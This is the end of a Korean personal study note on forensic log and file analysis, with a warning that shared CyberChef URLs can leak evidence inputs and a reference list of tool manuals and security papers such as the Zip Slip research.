    CyberChef의 주소에는 레시피뿐 아니라 **입력까지** 담길 수 있어서, 사건의 증거 문자열(내부 호스트 이름, 사용자 이름, 내부 주소가 들어 있을 수 있는)이 그대로 외부로 나갔을 수 있습니다. 그리고 그 주소가 공개 CyberChef 사이트를 가리킨다면, 받은 사람이 여는 순간 그 사이트에 접속하게 돼요(처리는 브라우저 안에서 이뤄지지만요). 레시피만 공유하려면 입력을 비운 뒤 주소를 복사하거나 레시피를 따로 저장해 보내고, 증거를 다룰 때는 격리 환경에 내려받은 사본을 씁니다.

## 참고 자료 { #references }

- 작업 환경에서 쓴 도구: GNU gzip 1.12(`zgrep`, `zcat`), GNU grep 3.11, GNU findutils 4.9.0(`find`, `xargs`), GNU coreutils 9.4(`ls`, `base64`, `sha256sum`), bash 5.2, GNU awk, glibc `iconv` 2.39, tshark·mergecap·capinfos 4.2.2, 7-Zip 23.01, Info-ZIP UnZip 6.00·Zip 3.0, `mmdblookup` 1.9.1, 파이썬 `mmdb-writer`, Elasticsearch 9.4.3. 실행 결과는 2026-12-09에 얻었습니다.
- GNU, [gzip 설명서](https://www.gnu.org/software/gzip/manual/gzip.html)(`--force`와 `--stdout`을 함께 쓰면 gzip이 아닌 입력을 그대로 내보냄, 즉 `zcat -f`), `zgrep`은 gzip 패키지의 `zgrep(1)` 설명서, [findutils 설명서](https://www.gnu.org/software/findutils/manual/html_mono/find.html)(`-print0`, `xargs -0`, `-P`). 확인: 2026-12-09.
- logrotate, [logrotate(8) 설명서](https://man7.org/linux/man-pages/man8/logrotate.8.html)(`rotate`, `compress`, `delaycompress`, `dateext`). 확인: 2026-12-09.
- Wireshark, [mergecap 설명서](https://www.wireshark.org/docs/man-pages/mergecap.html), [사용자 안내서: MaxMind Database Paths](https://wireshark.org/docs/wsug_html_chunked/ChMaxMindDbPaths.html), [Wiki: HowToUseGeoIP](https://wiki.wireshark.org/HowToUseGeoIP). 확인: 2026-12-09.
- PKWARE, [ZIP 파일 형식 명세(APPNOTE.TXT)](https://pkware.cachefly.net/webdocs/casestudies/APPNOTE.TXT)(전통 암호화, 중앙 디렉터리). 7-Zip은 설치본에 들어 있는 도움말과 `7z --help`(`l -slt`, `-mhe`, `-mem`).
- E. Biham, P. Kocher, "A Known Plaintext Attack on the PKZIP Stream Cipher", Fast Software Encryption 1994. ZipCrypto의 약점에 대한 고전 연구.
- Snyk, [Zip Slip 취약점 연구](https://security.snyk.io/research/zip-slip-vulnerability)(2018). 확인: 2026-12-09.
- MaxMind, [GeoLite 무료 데이터](https://dev.maxmind.com/geoip/geolite2-free-geolocation-data), [데이터베이스 갱신(geoipupdate)](https://dev.maxmind.com/geoip/updating-databases), [GeoIP.conf 설명](https://github.com/maxmind/geoipupdate/blob/main/doc/GeoIP.conf.md). 확인: 2026-12-09.
- Elastic, [GeoIP processor](https://www.elastic.co/docs/reference/enrich-processor/geoip-processor)(자동 내려받기, `database_file`, `properties`, 만료 태그). 확인: 2026-12-09.
- GCHQ, [CyberChef](https://github.com/gchq/CyberChef)(README: 브라우저 안 처리, 내려받아 실행, 주소에 담기는 레시피와 입력). 작업 이름은 저장소의 작업 목록에서 확인했습니다(v11.7.0, 확인: 2026-12-09).

!!! note "이 페이지에 대하여"
    여러 학습 자료를 바탕으로 직접 다시 쓴 개인 학습 노트입니다. 로그, pcap 조각, 압축 파일, 연습용 GeoIP 데이터베이스, 인코딩 예제는 모두 직접 만들었고, 사례와 이름은 가상입니다.
